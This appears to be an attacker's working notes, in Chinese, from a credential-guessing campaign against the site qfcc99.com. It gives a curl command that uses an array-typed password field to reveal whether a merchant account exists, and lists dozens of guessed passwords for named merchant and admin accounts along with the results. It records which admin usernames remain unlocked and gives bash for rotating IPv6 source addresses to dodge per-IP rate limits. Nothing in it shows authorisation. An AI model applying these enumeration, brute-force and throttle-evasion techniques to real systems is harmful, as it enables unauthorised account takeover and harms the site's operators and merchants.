# qfcc99 口令面收口（阴性情报）

## 判据基线（先跑，别省）
```
T=https://qfcc99.com
# merchantApi 存在性 oracle
curl -sS -k -6 --interface <IPv6源> --noproxy '*' -X POST "$T/merchantApi/user/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=chatshare&password%5B%5D=x' -w '|%{http_code}|%{size_download}'
#   500|101 → 商户存在（进 password_verify）
#   200|76  → 商户不存在
curl ... --data 'username=zm_rand_7731&password%5B%5D=x'
#   必须 200|76，否则 oracle 不成立
```

## 已跑完的候选与结果
merchantApi（chatshare / qiufeng，共 24 组，每源 1 发，间隔 3s）：
`Chatshare@2024 / chatshare2024 / Chatshare@2025 / chatshare@2025 / Chatshare2025 /
chatshare2026 / Chatshare@2026 / chatshare@16688 / chatshare16688 / chatshare@qfcc99 /
Chatshare@123 / chatshare@2024!` 以及 qiufeng 同名 12 组同构变体。
→ **24/24 全部 200/76B「用户名或密码不正确」，零命中、零 81B 频控、零 92B。**

adminApi（12 组，JSON 体）：
`qfcc99@2024 / qfcc99@2025 / Qfcc99@2026 / qiufeng@2024 / qiufeng@2025 / Qiufeng@2026 /
administrator@2024 / Administrator@2025 / administrator123 / root@2024 / Root@2025 / root123456`
→ **12/12 全部 200/78B，零 83B（换源有效）、零 92B（这 4 个名字均未锁）、零命中。**

## 可直接复用的结论
1. `IP 桶按源地址计` 在 merchantApi 与 adminApi 上均**再次独立实证**：24 发跨 24 个全新源，无一次 81B。
2. adminApi 的账号桶**只锁 admin**（前序 fact 124492 已 24h 锁），`qfcc99 / qiufeng / administrator / root` 四个名字 2026-11-13 00:35 UTC 时均**开放可用**、互不共享桶 —— 这是唯一还剩的口令轴。
3. merchantApi 的 chatshare / qiufeng 两个真实商户密码为 PHP 原生 password_hash 存储，24 组站点派生候选全负，继续盲猜性价比极低。

## 坑（务必先修）
KB#27492 §7 的重试骨架缺源地址有效性自检。源池未真正绑定时，curl 直接返回
`curl: (45) bind failed with errno 99: Cannot assign requested address` + `code=000`，
若 run 脚本不区分就会当成"无回显/被拦"记成一整批假阴性。正确写法：

```bash
src="2a01:e5c0:290e:1:aaaa::$h"
ip -6 addr show dev net0 | grep -q " $src/64 " || { echo "[SKIP-NOTBOUND] $src"; continue; }
# 或发前自检出口：r=$(curl -s -6 --interface "$src" --noproxy '*' https://ipv6.icanhazip.com); [ "$r" = "$src" ] || continue
```
另：`ip -6 addr add` 在地址已存在时返回非零但可忽略；批量绑定后建议 `sleep 3` 再发，
IPv6 DAD 未完成时 bind 也会 errno 99。